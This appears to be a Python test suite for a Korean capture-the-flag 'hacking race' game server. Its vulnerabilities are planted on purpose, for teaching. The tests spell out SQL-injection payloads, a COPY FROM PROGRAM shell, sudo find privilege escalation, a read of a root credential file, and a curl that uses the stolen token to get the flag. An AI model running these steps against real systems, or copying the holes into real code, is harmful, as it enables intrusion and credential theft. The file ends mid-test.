"""N1TRO GP 해킹 레이스 서버 테스트.  python tests.py"""
import base64
import http.client
import json
import os
import re
import sys
import tempfile
import threading
import time
import unittest
from unittest.mock import patch
from pathlib import Path

HERE = Path(__file__).resolve().parent
TMP = tempfile.mkdtemp(prefix="n1gp-race-test-")
os.environ["TOWER_PATH"] = str(Path(TMP) / "tower.json")
sys.path.insert(0, str(HERE))

# 테스트는 세션을 수십 개 만든다. 매 세션마다 랩 컨테이너를 다시 만들면 13초씩 걸려
# 타임아웃이 난다. 지금 떠 있는 랩을 그대로 쓰게 한다 (import 전에 설정해야 한다).
os.environ.setdefault("LAB_RESET", "0")

import game  # noqa: E402
import server  # noqa: E402

DASHES = "—–―ㅡ"  # em, en, 가로 막대, 한글 으


def b64(obj):
    return base64.urlsafe_b64encode(json.dumps(obj, separators=(",", ":")).encode()).rstrip(b"=").decode()


def age_session(driver, seconds):
    """그만큼 실제로 달린 것처럼 세션 시계를 당긴다.

    완주 랭킹은 "주장한 랩타임이 실제로 흐른 시간보다 빠르면 인정하지 않는다" 로 거르므로
    (game.py 의 lap), 랩을 즉시 쏘는 테스트는 실제 경과를 흉내 내야 한다.
    """
    for s in server.SESSIONS.values():
        if s.driver == driver and not s.done and s.go_at is not None:
            now = time.monotonic()
            with s.lock:
                if s.go_at > now - seconds:      # 빨간불 지연까지 포함해 충분히 당긴다
                    shift = s.go_at - (now - seconds)
                    s.go_at -= shift
                    s.cap_at -= shift
                s._lap_wall_at = now - seconds
            return s
    raise AssertionError("세션을 찾지 못했습니다: " + driver)


class Client:
    def __init__(self, port):
        self.port = port
        self.cookie = None
        self.token = None

    def req(self, method, path, body=None, headers=None, raw=None):
        conn = http.client.HTTPConnection("127.0.0.1", self.port, timeout=10)
        h = dict(headers or {})
        data = raw
        if body is not None:
            data = json.dumps(body).encode()
            h.setdefault("Content-Type", "application/json")
        if self.cookie:
            h["Cookie"] = self.cookie
        conn.request(method, path, body=data, headers=h)
        resp = conn.getresponse()
        text = resp.read().decode("utf-8")
        set_cookie = resp.getheader("Set-Cookie")
        if set_cookie:
            self.cookie = set_cookie.split(";", 1)[0]
        conn.close()
        try:
            payload = json.loads(text)
        except ValueError:
            payload = text
        return resp.status, payload, resp

    def api(self, method, path, body=None, token=None):
        h = {"Authorization": f"Bearer {token or self.token}"}
        return self.req(method, path, body, h)

    def found(self):
        return set(self.req("GET", "/api/session/state")[1]["found"])


class RaceTests(unittest.TestCase):
    @classmethod
    def setUpClass(cls):
        cls.httpd = server.Server(("127.0.0.1", 0), server.Handler)
        cls.port = cls.httpd.server_address[1]
        threading.Thread(target=cls.httpd.serve_forever, daemon=True).start()

    @classmethod
    def tearDownClass(cls):
        cls.httpd.shutdown()
        cls.httpd.server_close()

    def setUp(self):
        server.TOWER.reset()
        with server.LOCK:
            server.SESSIONS.clear()

    def race(self, name="테스터", compound="medium"):
        c = Client(self.port)
        st, data, _ = c.req("POST", "/api/session/start", {"driver": name})
        self.assertEqual(st, 200, data)
        self.assertNotIn("token", data)  # 브리핑 단계에서는 시계도 토큰도 없다
        st, ready, _ = c.req("POST", "/api/session/ready", {"starting_compound": compound})
        self.assertEqual(st, 200, ready)
        c.token = ready["token"]
        c.ready = ready
        return c

    def _session(self, driver):
        return next(s for s in reversed(list(server.SESSIONS.values())) if s.driver == driver)

    def _pit_stop(self, client, driver, compound="hard"):
        session = self._session(driver)
        age_session(driver, 5)
        if session.owned["tyre_" + compound] < 1:
            self.assertEqual(client.api("POST", "/api/v1/shop/order", {"item": "tyre_" + compound, "qty": 1})[0], 200)
        st, entered, _ = client.api("POST", "/api/v1/pit/enter", {})
        self.assertEqual(st, 200, entered)
        visit = entered["visit_id"]
        st, fitted, _ = client.api("POST", "/api/v1/pit/tyres", {"compound": compound, "visit_id": visit})
        self.assertEqual(st, 200, fitted)
        with session.lock:
            session._pit_visit["fitted_at"] -= game.PIT_SERVICE_S + 0.1
        st, completed, _ = client.api("POST", "/api/v1/pit/complete", {"visit_id": visit})
        self.assertEqual(st, 200, completed)
        return visit, completed

    def _fulfill_pits(self, client, driver):
        session = self._session(driver)
        while session.pit_stops < session.required_pit_stops:
            self._pit_stop(client, driver)

    # 기본 -----------------------------------------------------------------

    def test_static_and_headers(self):
        c = Client(self.port)
        st, body, resp = c.req("GET", "/")
        self.assertEqual(st, 200)
        self.assertIn("default-src 'self'", resp.getheader("Content-Security-Policy"))
        self.assertIsNone(resp.getheader("Connection-Allowlist"))
        self.assertIn('id="rankopen"', body)
        self.assertIn('id="rankings"', body)
        self.assertIn("랭킹 보기", body)
        st, game_js, _ = c.req("GET", "/game3d.js")
        self.assertEqual(st, 200)
        self.assertIn("'/api/tower'", game_js)
        st, tower, _ = c.req("GET", "/api/tower")
        self.assertEqual(st, 200)
        self.assertEqual(sorted(tower["boards"]), ["finish", "flag"])
        for bad in ("/../server.py", "/..%2fserver.py", "/%2e%2e/game.py", "/data/tower.json"):
            self.assertEqual(c.req("GET", bad)[0], 404, bad)
        for page in ("/tower", "/booth"):
            self.assertEqual(c.req("GET", page)[0], 200, page)
        for name in ("shared.js", "track3d.js", "race3d.js", "gl3d.js", "net.js", "game3d.js", "game.css",
                     "tower.js", "tower.css"):
            self.assertEqual(c.req("GET", "/" + name)[0], 200, name)
        # 해킹 툴킷은 없다. 부스 화면은 게임 하나이고 취약점은 전부 서버 쪽에 있다.
        for gone in ("/kit", "/kit.html", "/kit.js", "/kit.css"):
            self.assertEqual(c.req("GET", gone)[0], 404, gone)

    def test_connection_allowlist_header_is_path_scoped(self):
        c = Client(self.port)
        public = (Path(TMP) / "allowlist-public").resolve()
        (public / "caA").mkdir(parents=True, exist_ok=True)
        (public / "caA" / "worker.js").write_text("self.ok = true;", encoding="utf-8")
        (public / "caA" / "sw.js").write_text("self.arm = 'A';", encoding="utf-8")
        (public / "caB").mkdir(parents=True, exist_ok=True)
        (public / "caB" / "sw.js").write_text("self.arm = 'B';", encoding="utf-8")
        (public / "ca.html").write_text("<!doctype html><title>connection allowlist</title>", encoding="utf-8")
        (public / "ca-probe").write_text("probe-readable", encoding="utf-8")

        with patch.object(server, "PUBLIC", public):
            responses = {path: c.req("GET", path) for path in
                         ("/ca.html", "/caA/sw.js", "/caB/sw.js", "/ca-probe")}
            for path, (status, _, resp) in responses.items():
                self.assertEqual(status, 200, path)
                self.assertIn("default-src 'self'", resp.getheader("Content-Security-Policy"), path)
                self.assertEqual(resp.getheader("Referrer-Policy"), "no-referrer", path)
                self.assertEqual(resp.getheader("X-Frame-Options"), "SAMEORIGIN", path)
            self.assertEqual(responses["/caA/sw.js"][2].getheader("Connection-Allowlist"),
                             '("https://grand-prix.n1tro.org/caA/*")')
            for path in ("/ca.html", "/caB/sw.js", "/ca-probe"):
                self.assertIsNone(responses[path][2].getheader("Connection-Allowlist"), path)
            self.assertEqual(responses["/ca-probe"][2].getheader("Content-Type"), "text/plain; charset=utf-8")
            self.assertIsNone(c.req("GET", "/caA/worker.js")[2].getheader("Connection-Allowlist"))

    def test_start_rules(self):
        c = Client(self.port)
        self.assertEqual(c.req("POST", "/api/session/start", {"driver": ""})[0], 400)
        self.assertEqual(c.req("POST", "/api/session/start", {"driver": "가" * 15})[0], 400)
        self.assertEqual(c.req("POST", "/api/session/start", raw=b"driver=x",
                               headers={"Content-Type": "application/x-www-form-urlencoded"})[0], 400)
        st, data, resp = c.req("POST", "/api/session/start", {"driver": " 해커​ "})
        self.assertEqual(st, 200)
        self.assertEqual(data["driver"], "해커")
        self.assertIn("HttpOnly", resp.getheader("Set-Cookie"))
        self.assertIn("SameSite=Strict", resp.getheader("Set-Cookie"))
        self.assertEqual(c.req("GET", "/api/v1/me")[0], 409)  # 준비 완료 전에는 게임 API 가 잠겨 있다
        self.assertEqual(c.req("POST", "/api/session/hint", {"vuln": "V1", "level": 1})[0], 409)
        self.assertEqual(c.req("POST", "/api/session/ready", {})[0], 200)
        # 새로고침하고 돌아온 참가자다. 시계를 다시 켜지 않고 지금 판을 그대로 돌려준다.
        st, again, _ = c.req("POST", "/api/session/ready", {})
        self.assertEqual((st, again["resumed"]), (200, True))
        self.assertGreater(again["lights_ms"], 0)
        self.assertTrue(0 < again["cap_ms"] <= 606000, again["cap_ms"])  # 남은 시간이지 새 10분이 아니다

    def test_no_session(self):
        c = Client(self.port)
        self.assertEqual(c.req("GET", "/api/v1/me")[0], 401)
        c.cookie = "n1gp=deadbeef.nope"
        self.assertEqual(c.req("GET", "/api/session/state")[0], 401)

    def test_token_required(self):
        c = self.race()
        self.assertEqual(c.req("GET", "/api/v1/garage/car")[0], 401)
        st, me, _ = c.api("GET", "/api/v1/me")
        self.assertEqual((st, me["role"], me["team"], me["alg"]), (200, "driver", 7, "HS256"))
        head, body, sig = c.token.split(".")
        forged = f"{head}.{b64({**json.loads(base64.urlsafe_b64decode(body + '==')), 'role': 'race_control'})}.{sig}"
        self.assertEqual(c.api("GET", "/api/v1/me", token=forged)[0], 401)  # HS256 서명은 제대로 검사한다
        self.assertEqual(c.api("GET", "/api/v1/me", token="a.b")[0], 401)
        self.assertEqual(c.api("GET", "/api/v1/me", token=f"{b64({'alg': 'RS256'})}.{body}.{sig}")[0], 401)

    # 취약점 6개 ---------------------------------------------------------------

    def test_v1_lap_time_trusted(self):
        c = self.race()
        st, out, _ = c.api("POST", "/api/v1/laps", {"lap": 1, "lap_ms": 61234, "sectors": [20000, 21000, 20234]})
        self.assertEqual((st, out["lap_ms"]), (200, 61234))
        self.assertNotIn("V1", c.found())
        self.assertEqual(c.api("POST", "/api/v1/laps", {"lap": 2, "lap_ms": -5})[0], 400)
        self.assertEqual(c.api("POST", "/api/v1/laps", {"lap": 9, "lap_ms": 50000})[0], 400)
        st, out, _ = c.api("POST", "/api/v1/laps", {"lap": 2, "lap_ms": 1000})
        self.assertEqual((st, out["best_ms"], out["fastest_lap"]), (200, 1000, True))
        self.assertIn("V1", c.found())

    def test_v2_radio_idor(self):
        c = self.race()
        st, mine, _ = c.api("GET", "/api/v1/teams/7/radio")
        self.assertEqual(st, 200)
        self.assertNotIn("V2", c.found())
        st, apex, _ = c.api("GET", "/api/v1/teams/1/radio")
        self.assertEqual((st, apex["name"]), (200, "APEX"))
        self.assertTrue(any("engine_map" in m["text"] for m in apex["messages"]))
        self.assertFalse(any("engine_map" in m["text"] or "서버" in m["text"] for m in mine["messages"]))
        self.assertIn("V2", c.found())
        self.assertEqual(c.api("GET", "/api/v1/teams/99/radio")[0], 404)
        self.assertEqual(c.api("GET", "/api/v1/teams/abc/radio")[0], 400)

    def test_v3_mass_assignment(self):
        c = self.race()
        st, car, _ = c.api("PATCH", "/api/v1/garage/car", {"front_wing": 2, "rear_wing": 4})
        self.assertEqual((st, car["rear_wing"], car["power_kw"]), (200, 4, 740))
        self.assertNotIn("V3", c.found())
        self.assertEqual(c.api("PATCH", "/api/v1/garage/car", {"rear_wing": 9})[0], 400)
        self.assertEqual(c.api("PATCH", "/api/v1/garage/car", {"power_kw": "max"})[0], 400)
        st, car, _ = c.api("PATCH", "/api/v1/garage/car", {"rear_wing": 2, "power_kw": 960, "drs": "always",
                                                           "unknown_field": 1})
        self.assertEqual((st, car["power_kw"], car["drs"]), (200, 960, "always"))
        self.assertNotIn("unknown_field", car)
        self.assertIn("V3", c.found())

    def test_v4_negative_order(self):
        c = self.race()
        st, out, _ = c.api("POST", "/api/v1/shop/order", {"item": "n1tro", "qty": 1})
        self.assertEqual(st, 402)
        self.assertIn("보유 300", out["detail"])
        self.assertEqual(c.api("POST", "/api/v1/shop/order", {"item": "tyre_soft", "qty": 1.5})[0], 400)
        self.assertEqual(c.api("POST", "/api/v1/shop/order", {"item": "tyre_soft", "qty": 0})[0], 400)
        st, out, _ = c.api("POST", "/api/v1/shop/order", {"item": "tyre_soft", "qty": 1})
        self.assertEqual((st, out["wallet"]), (200, 180))
        self.assertNotIn("V4", c.found())
        st, out, _ = c.api("POST", "/api/v1/shop/order", {"item": "tyre_hard", "qty": -100})
        self.assertEqual((st, out["wallet"]), (200, 7180))
        self.assertIn("V4", c.found())
        st, out, _ = c.api("POST", "/api/v1/shop/order", {"item": "n1tro", "qty": 1})
        self.assertEqual((st, out["owned"]["n1tro"]), (200, 1))
        age_session("테스터", 5)
        visit = c.api("POST", "/api/v1/pit/enter", {})[1]["visit_id"]
        st, out, _ = c.api("POST", "/api/v1/pit/tyres", {"compound": "soft", "visit_id": visit})
        self.assertEqual((st, out["owned"]["tyre_soft"]), (200, 0))
        self.assertEqual(c.api("POST", "/api/v1/pit/tyres", {"compound": "soft", "visit_id": visit})[0], 200)
        with self._session("테스터").lock:
            self._session("테스터")._pit_visit["fitted_at"] -= game.PIT_SERVICE_S + 0.1
        c.api("POST", "/api/v1/pit/complete", {"visit_id": visit})
        next_visit = c.api("POST", "/api/v1/pit/enter", {})[1]["visit_id"]
        self.assertEqual(c.api("POST", "/api/v1/pit/tyres", {"compound": "soft", "visit_id": next_visit})[0], 409)

    # 레드팀 체인 -------------------------------------------------------------
    # V5 는 체인 1단계로 옮겼다. 검색은 이제 lab/ 의 PostgreSQL 로 간다.
    # 이 테스트들은 랩이 떠 있어야 한다 (py -I lab/reset.py). 안 떠 있으면 건너뛴다.

    def lab_up(self):
        import lab_link
        return lab_link.lab_health().get("ok") is True

    def test_s2_clue_is_versioned_and_secret_free(self):
        text = (HERE / "lab" / "db" / "init.sql").read_text(encoding="utf-8")
        for clue in ("COPY FROM PROGRAM", "maint_out", "SELECT"):
            self.assertIn(clue, text)
        for secret in ("DESIGN_TOKEN=", "DESIGN_URL=", "TEAM_N1TRO{", "dsn_"):
            self.assertNotIn(secret, text)

    def test_chain_entry_is_the_search_box(self):
        if not self.lab_up():
            self.skipTest("부스 랩이 떠 있지 않습니다. lab/reset.py 로 띄우고 다시 돌리세요.")
        c = self.race()
        from urllib.parse import quote
        st, out, _ = c.req("GET", "/api/v1/standings?driver=")
        self.assertEqual(st, 200)
        self.assertEqual(len(out["rows"]), 10)              # 보이는 드라이버 10명
        normal_blob = "\n".join(str(cell) for row in out["rows"] for cell in row)
        self.assertNotIn("COPY FROM PROGRAM", normal_blob)  # 숨은 행을 꺼내기 전에는 단서도 안 보인다
        self.assertNotIn("maint_out", normal_blob)
        self.assertEqual(out["chain"]["done"], 0)           # 평범한 검색은 진행 없음
        self.assertEqual(out["chain"]["current"], "S1")
        self.assertFalse(out["chain"]["shell_unlocked"])

        # 따옴표 하나는 에러만 드러낸다. 그것만으로는 단계 통과가 아니다.
        st, out, _ = c.req("GET", "/api/v1/standings?driver=" + quote("'", safe=""))
        self.assertEqual(st, 200)
        self.assertIn("unterminated quoted string", out["db_error"])
        self.assertEqual(out["chain"]["done"], 0)

        # 숨은 운영 메모가 나오면 1단계 통과.
        st, out, _ = c.req("GET", "/api/v1/standings?driver=" + quote("' OR 1=1 --", safe=""))
        self.assertEqual(st, 200)
        self.assertTrue(any("레이스 컨트롤 메모" in str(c2) for r in out["rows"] for c2 in r))
        clue_blob = "\n".join(str(cell) for row in out["rows"] for cell in row)
        for clue in ("COPY FROM PROGRAM", "maint_out", "SELECT"):
            self.assertIn(clue, clue_blob)
        for secret in ("DESIGN_TOKEN=", "DESIGN_URL=", "TEAM_N1TRO{", "dsn_"):
            self.assertNotIn(secret, clue_blob)
        self.assertEqual(out["chain"]["done"], 1)
        self.assertEqual(out["chain"]["current"], "S2")
        self.assertEqual(out["chain"]["points"], 200)
        self.assertTrue(all(not stage["hints"] for stage in out["chain"]["stages"]))

    def test_chain_shell_is_gated_on_stage_two(self):
        if not self.lab_up():
            self.skipTest("부스 랩이 떠 있지 않습니다.")
        import lab_link
        from urllib.parse import quote
        c = self.race()
        # 2단계 전에는 셸이 잠겨 있다.
        st, out, _ = c.api("POST", "/api/v1/chain/shell", {"cmd": "id"})
        self.assertEqual((st, out["error"]), (409, "shell_locked"))

        payload = lab_link.shell_payload("id", "t")
        st, out, _ = c.req("GET", "/api/v1/standings?driver=" + quote(payload, safe=""))
        self.assertEqual(st, 200)
        self.assertEqual(out["chain"]["done"], 2)           # 1단계도 함께 인정된다
        self.assertTrue(out["chain"]["shell_unlocked"])

        # 이제 셸이 열린다. 명령은 2단계 구문으로 감싸여 나간다.
        st, out, _ = c.api("POST", "/api/v1/chain/shell", {"cmd": "id"})
        self.assertEqual(st, 200)
        self.assertTrue(any("(postgres)" in x for x in out["lines"]))
        self.assertEqual(c.api("POST", "/api/v1/chain/shell", {"cmd": ""})[0], 400)

    def test_chain_root_then_flag(self):
        if not self.lab_up():
            self.skipTest("부스 랩이 떠 있지 않습니다.")
        import lab_link
        from urllib.parse import quote
        c = self.race()
        payload = lab_link.shell_payload("id", "t")
        c.req("GET", "/api/v1/standings?driver=" + quote(payload, safe=""))

        st, out, _ = c.api("POST", "/api/v1/chain/shell", {"cmd": r"sudo find . -exec id \; -quit"})
        self.assertEqual(st, 200)
        self.assertTrue(any("uid=0(root)" in x for x in out["lines"]))
        self.assertEqual(len(out["lines"]), 1)              # -quit 가 한 줄로 끊는다
        self.assertEqual(out["chain"]["done"], 2)         # root 문자열만으로는 3단계 증거가 아니다

        st, out, _ = c.api("POST", "/api/v1/chain/shell",
                           {"cmd": r"sudo find /root/backup/design.env -exec cat {} \;"})
        blob = "\n".join(out["lines"])
        m = re.search(r"DESIGN_TOKEN=(\S+)", blob)
        u = re.search(r"DESIGN_URL=(\S+)", blob)
        self.assertTrue(m and u, blob)
        self.assertEqual(out["chain"]["done"], 3)         # 그 판의 root 전용 토큰이 증거다

        st, out, _ = c.api("POST", "/api/v1/chain/shell",
                           {"cmd": "curl -s -H 'Authorization: Bearer %s' %s" % (m.group(1), u.group(1))})
        self.assertEqual(st, 200)
        self.assertTrue(any("TEAM_N1TRO{" in x for x in out["lines"]), out["lines"])
        self.assertEqual(out["chain"]["done"], 4)
        self.assertIsNone(out["chain"]["current"])
        self.assertEqual(out["chain"]["points"], out["chain"]["max_points"])

    def test_chain_hints_open_on_their_own(self):
        import lab_link
        cs = lab_link.ChainState(flag="TEAM_N1TRO{test_only}", now=0.0)
        self.assertEqual(cs.tick(29.0), [])
        opened = cs.tick(30.0)
        self.assertEqual([(s, l) for s, l, _ in opened], [("S1", 1)])
        self.assertEqual([(s, l) for s, l, _ in cs.tick(60.0)], [("S1", 2)])
        self.assertEqual(cs.points(), -2 * lab_link.HINT_COST)
        # 단계를 풀면 다음 단계 시계가 그 시점부터 다시 시작한다.
        cs.observe({"rows": [[None, "[레이스 컨트롤 메모] x", None, None]], "statements": 1}, 70.0)
        self.assertEqual(cs.current(), "S2")
        self.assertEqual(cs.tick(114.0), [])
        self.assertEqual([(s, l) for s, l, _ in cs.tick(115.0)], [("S2", 1)])

    def test_chain_credits_lower_stages(self):
        import lab_link
        cs = lab_link.ChainState(flag="TEAM_N1TRO{test_only}", now=0.0, token="dsn_current")
        cs.observe({"rows": [[None, "DESIGN_TOKEN=dsn_current", None, None]], "statements": 3}, 5.0)
        self.assertEqual(sorted(cs.found), ["S1", "S2", "S3"])
        self.assertEqual(cs.board(6.0)["current"], "S4")

    def test_chain_payload_escapes_single_quotes(self):
        import lab_link
        p = lab_link.shell_payload("curl -H 'Authorization: Bearer x'")
        self.assertIn("''Authorization: Bearer x''", p)
        self.assertNotIn("'Authorization", p.replace("''Authorization", ""))

    def test_forged_markers_are_not_evidence(self):
        """참가자가 자기 검색어에 써 넣은 표시는 단계 증거가 아니다.

        이게 없으면 `' UNION SELECT NULL,'uid=0(root)',NULL,NULL --` 한 줄로 3단계까지
        올라가고, flag 모양 문자열 하나로 4단계 1000점이 나온다 (2026-11-15 실측).
        """
        import lab_link
        cs = lab_link.ChainState(flag="TEAM_N1TRO{real_one}", now=0.0, token="dsn_abcdef")
        union = "' UNION SELECT NULL,'uid=0(root) gid=0(root)',NULL,NULL --"
        one = {"rows": [[None, "uid=0(root) gid=0(root)", None, None]], "statements": 1}
        self.assertEqual(cs.observe(one, 1.0, query=union), [])
        self.assertEqual(cs.board(1.0)["done"], 0)
        # 이어붙이기로 쪼개 넣어도 안 된다. 한 문장 안에서 만든 표시는 증거가 아니다.
        split = "' UNION SELECT NULL,'uid='||'0(root)',NULL,NULL --"
        self.assertIsNone(lab_link.classify(one, flag="TEAM_N1TRO{real_one}", query=split))
        self.assertIsNone(lab_link.classify(
            {"rows": [[None, "TEAM_N1TRO{real_one}", None, None]], "statements": 1},
            flag="TEAM_N1TRO{real_one}", query="' UNION SELECT NULL,'TEAM_N1TRO{real_on'||'e}' --"))
        # flag 는 모양이 아니라 그 판의 값으로 판정한다
        self.assertIsNone(lab_link.classify({"rows": [[None, "TEAM_N1TRO{made_up}", None, None]],
                                             "statements": 3}, flag="TEAM_N1TRO{real_one}"))
        # 서버가 그 판의 값을 모를 때도 모양만 맞는 문자열은 증거가 아니다
        self.assertIsNone(lab_link.classify({"rows": [[None, "TEAM_N1TRO{made_up}", None, None]],
                                             "statements": 3}))
        # DB 오류 메시지는 참가자 입력을 되돌려 주므로 판정에 쓰지 않는다
        self.assertIsNone(lab_link.classify({"rows": [], "db_error": "... uid=0(root) ...",
                                             "statements": 3}))
        # root 출력도 현재 판의 토큰이 아니면 3단계 증거가 아니다
        got = cs.observe({"rows": [[None, "uid=0(root) gid=0(root)", None, None]], "statements": 3}, 2.0,
                         query=r"sudo find . -exec id \; -quit")
        self.assertEqual(got, [])
        old = cs.observe({"rows": [[None, "DESIGN_TOKEN=dsn_old", None, None]], "statements": 3}, 2.0,
                         query="base64 -d")
        self.assertEqual(old, [])
        # 그 판의 난수 토큰은 한 문장으로 꺼내 와도 인정한다 (정공법을 막지 않는다)
        cs2 = lab_link.ChainState(flag="TEAM_N1TRO{real_one}", now=0.0, token="dsn_abcdef")
        self.assertEqual(cs2.observe({"rows": [[None, "DESIGN_TOKEN=dsn_abcdef", None, None]],
                                      "statements": 1}, 1.0, query="pg_read_file"), ["S1", "S2", "S3"])
        from lab import reset as lab_reset
        original_rnd = lab_reset.rnd
        lengths = []
        try:
            lab_reset.rnd = lambda n: lengths.append(n) or "7f3a"
            self.assertEqual(lab_reset.make_flag(), "TEAM_N1TRO{do_y0u_kn0w_sql_injecti0n_7f3a}")
            self.assertEqual(lengths, [4])
        finally:
            lab_reset.rnd = original_rnd

    def test_second_racer_does_not_wipe_the_running_lab(self):
        """두 번째 사람은 그대로 시작할 수 있고, 그 대신 랩을 다시 만들지 않는다.

        랩이 하나뿐이라 새 판마다 재생성하면 달리던 사람의 체인이 끊긴다. 막아야 하는 것은
        새 참가자가 아니라 재생성이다.
        """
        self.race("먼저")
        c = Client(self.port)
        st, out, _ = c.req("POST", "/api/session/start", {"driver": "나중"})
        self.assertEqual(st, 200, out)                      # 동시 플레이는 막지 않는다
        later = next(s for s in server.SESSIONS.values() if s.driver == "나중")
        later._lab_thread.join(timeout=30)
        self.assertFalse(later._reset_lab)                  # 재생성하지 않기로 했고
        self.assertTrue(later._lab_reset.get("reused"))     # 떠 있는 랩을 그대로 썼다

    def test_hint_clock_pauses_while_lab_is_down(self):
        """랩이 끊긴 동안에는 힌트가 저절로 열리지 않는다 (아무것도 못 하는데 20점씩 깎이던 문제)."""
        import lab_link
        cs = lab_link.ChainState(flag="x", now=0.0)
        cs.shift(100.0)
        self.assertEqual(cs.tick(100.0), [])
        self.assertEqual([(s, l) for s, l, _ in cs.tick(130.0)], [("S1", 1)])

    def test_chain_only_session_is_recorded(self):
        """체인만 푼 참가자도 기록은 남는다. 보너스 과제를 안 건드려도, 한 바퀴도 안 돌아도."""
        c = self.race("체인만")
        s = next(x for x in server.SESSIONS.values() if x.driver == "체인만" and not x.done)
        s.chain.token = "dsn_chain_test"
        s.chain.observe({"rows": [[None, "DESIGN_TOKEN=dsn_chain_test", None, None]],
                         "statements": 3}, time.monotonic())
        res = c.req("POST", "/api/session/finish", {"reason": "quit"})[1]
        self.assertEqual((res["chain_done"], res["found"]), (3, []))
        self.assertEqual(res["hack_points"], 800)              # 결과 화면 점수에는 그대로 들어간다
        tower = c.req("GET", "/api/tower")[1]
        self.assertEqual(tower["count"], 1)                    # 기록됐다
        self.assertEqual(sorted(tower["boards"]), ["finish", "flag"])   # 랭킹은 두 부문뿐
        self.assertEqual((tower["boards"]["flag"], tower["boards"]["finish"]), ([], []))

    # 설계도(flag) 제출과 회수 시각 ------------------------------------------

    def _arm_flag(self, driver, flag, aged=0):
        """그 세션의 그 판 flag 를 테스트가 아는 값으로 고정한다."""
        s = next(x for x in server.SESSIONS.values() if x.driver == driver and not x.done)
        if aged:
            age_session(driver, aged)
        with s.lock:
            s.lab_flag = flag
            s.chain.flag = flag
        return s

    def test_flag_submission_records_the_time(self):
        """맞는 설계도를 제출하면 4단계가 인정되고 회수 시각이 플래그 제출 랭킹에 오른다."""
        c = self.race("제출자")
        s = self._arm_flag("제출자", "TEAM_N1TRO{submit_me}", aged=6)
        # 같은 판에서 3단계를 풀기 전에는 맞는 값도 받지 않는다.
        st, locked, _ = c.api("POST", "/api/v1/chain/flag", {"flag": "TEAM_N1TRO{submit_me}"})
        self.assertEqual((st, locked["error"]), (409, "flag_locked"))
        self.assertEqual((s.flag_ms, s.flag_tries, s.chain.board(time.monotonic())["done"]), (None, 0, 0))
        s.chain.credit("S3", time.monotonic())
        st, out, _ = c.api("POST", "/api/v1/chain/flag", {"flag": "  TEAM_N1TRO{submit_me}  "})
        self.assertEqual(st, 200, out)
        self.assertTrue(out["accepted"])
        self.assertTrue(out["first"])
        self.assertGreater(out["flag_ms"], 0)
        self.assertEqual(out["chain"]["done"], 4)
        # 정답을 확인한 요청이 끝나는 즉시 타워와 디스크에 기록한다. 레이스 종료를 기다리지 않는다.
        immediate = c.req("GET", "/api/tower")[1]["boards"]["flag"]
        self.assertEqual([(r["driver"], r["flag_ms"]) for r in immediate], [("제출자", out["flag_ms"])])
        self.assertNotIn("run_id", immediate[0])
        self.assertEqual(len(server.TOWER.records), 1)
        reloaded = server.Tower(server.TOWER.path).payload()["boards"]["flag"]
        self.assertEqual([(r["driver"], r["flag_ms"]) for r in reloaded], [("제출자", out["flag_ms"])])
        # 같은 값을 다시 제출해도 같은 판의 타워 행을 중복 생성하지 않는다.
        st, again, _ = c.api("POST", "/api/v1/chain/flag", {"flag": "TEAM_N1TRO{submit_me}"})
        self.assertEqual(st, 200, again)
        self.assertTrue(again["accepted"])
        self.assertFalse(again["first"])
        self.assertEqual(len(server.TOWER.records), 1)
        # 제출 경로는 처음부터 응답에 실려 나간다 (게임 화면이 아니라 패킷의 단서다)
        self.assertEqual(out["chain"]["flag_submit"]["path"], "/api/v1/chain/flag")
        res = c.req("POST", "/api/session/finish", {"reason": "flag"})[1]
        self.assertEqual((res["flag_ms"], res["flag_via"]), (out["flag_ms"], "submit"))
        self.assertEqual(len(server.TOWER.records), 1)
        self.assertTrue(server.TOWER.records[0]["run_id"])
        self.assertNotEqual(server.TOWER.records[0]["run_id"], s.sid)
        board = c.req("GET", "/api/tower")[1]["boards"]["flag"]
        self.assertEqual([(r["driver"], r["flag_ms"]) for r in board], [("제출자", out["flag_ms"])])

    def test_flag_submission_rejects_a_wrong_string(self):
        """틀린 문자열은 단계도 시각도 주지 않는다."""
        c = self.race("오답")
        s = self._arm_flag("오답", "TEAM_N1TRO{right_one}")
        s.chain.credit("S3", time.monotonic())   # 기록 자체는 남는 참가자로 만든다
        st, out, _ = c.api("POST", "/api/v1/chain/flag", {"flag": "TEAM_N1TRO{made_up}"})
        self.assertEqual(st, 200, out)
        self.assertFalse(out["accepted"])
        self.assertEqual(out["tries"], 1)
        self.assertEqual(out["chain"]["done"], 3)
        self.assertEqual(c.api("POST", "/api/v1/chain/flag", {"flag": "   "})[0], 400)
        self.assertEqual(c.api("POST", "/api/v1/chain/flag", {"flag": "x" * 301})[0], 400)
        res = c.req("POST", "/api/session/finish", {"reason": "quit"})[1]
        self.assertIsNone(res["flag_ms"])
        tower = c.req("GET", "/api/tower")[1]
        self.assertEqual(tower["count"], 1)                # 기록은 남고
        self.assertEqual(tower["boards"]["flag"], [])     # 플래그 제출 랭킹에는 안 오른다

    def test_flag_time_is_stamped_without_submitting(self):
        """랩 응답에 설계도가 나타난 순간 시계가 선다. 제출란을 못 찾은 사람이 손해 보지 않는다."""
        c = self.race("자동")
        s = self._arm_flag("자동", "TEAM_N1TRO{auto_one}", aged=9)
        now = time.monotonic()
        with s.lock:   # standings() 가 랩 응답을 받은 뒤에 하는 일과 같다
            s._stage_events(s.chain.observe(
                {"rows": [[None, "TEAM_N1TRO{auto_one}", None, None]], "statements": 3}, now), now)
        self.assertEqual(sorted(s.chain.found), ["S1", "S2", "S3", "S4"])
        auto = s.flag_ms
        self.assertGreater(auto, 0)
        self.assertEqual(s.flag_via, "lab")
        # 다음 API 응답이 공통 settle 경로를 지나며 자동 검출도 즉시 영속화한다.
        self.assertEqual(c.api("GET", "/api/v1/teams")[0], 200)
        board = c.req("GET", "/api/tower")[1]["boards"]["flag"]
        self.assertEqual([(r["driver"], r["flag_ms"]) for r in board], [("자동", auto)])
        # 뒤늦게 제출해도 그 시각을 덮어쓰지 않는다
        st, out, _ = c.api("POST", "/api/v1/chain/flag", {"flag": "TEAM_N1TRO{auto_one}"})
        self.assertEqual(st, 200, out)
        self.assertTrue(out["accepted"])
        self.assertFalse(out["first"])
        self.assertEqual((out["flag_ms"], out["via"]), (auto, "lab"))

    def test_flag_board_keeps_the_fastest_run_per_driver(self):
        """같은 드라이버가 두 판을 뛰면 빠른 쪽만 남는다."""
        for name, flag, aged in (("두판", "TEAM_N1TRO{slow}", 120), ("두판", "TEAM_N1TRO{fast}", 20)):
            c = self.race(name)
            s = self._arm_flag(name, flag, aged=aged)
            s.chain.credit("S3", time.monotonic())
